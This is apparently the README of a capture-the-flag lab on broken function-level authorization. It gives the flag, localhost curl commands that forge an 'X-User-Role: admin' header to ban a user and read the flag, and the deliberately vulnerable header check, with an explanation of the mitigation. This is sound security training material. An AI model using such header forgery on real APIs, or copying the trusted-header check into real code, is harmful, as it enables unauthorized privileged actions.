# Broken Function Level Authorization (BFLA) — Hard

**Category:** 07-api
**Flag:** `FLAG{bfla_hard_ok}`

## Objective

The role now comes from a header, `X-User-Role`, instead of the
request body. That's a legitimate pattern — if, and only if, something
in front of this service actually strips a client-supplied value
before forwarding the request. Nothing does, here.

## Run

```bash
./run.sh   # port 15203
```

## Curl

```bash
curl -s -X POST http://localhost:15203/register -H 'Content-Type: application/json' -d '{"username":"attacker","password":"p"}'
TOKEN=$(curl -s -X POST http://localhost:15203/login -H 'Content-Type: application/json' -d '{"username":"attacker"}' | python3 -c "import sys,json;print(json.load(sys.stdin)['token'])")

curl -s -X POST http://localhost:15203/api/admin/users/1/ban \
  -H "Authorization: Bearer $TOKEN" -H "X-User-Role: admin"
curl -s http://localhost:15203/api/admin/flag -H "Authorization: Bearer $TOKEN"
```

## The Bug

```js
if (req.headers['x-user-role'] !== 'admin') return res.status(403)...;   // 🚨 trusts a client-settable header
```

Trusted-header patterns (`X-User-Role`, `X-Forwarded-*`-style headers)
are only as safe as the infrastructure that's supposed to strip a
client-supplied value and set the real one — a reverse proxy or
gateway sitting in front of the app. This deployment has no such
gateway, so the header is exactly as trustworthy as any other
client-controlled input: not at all.
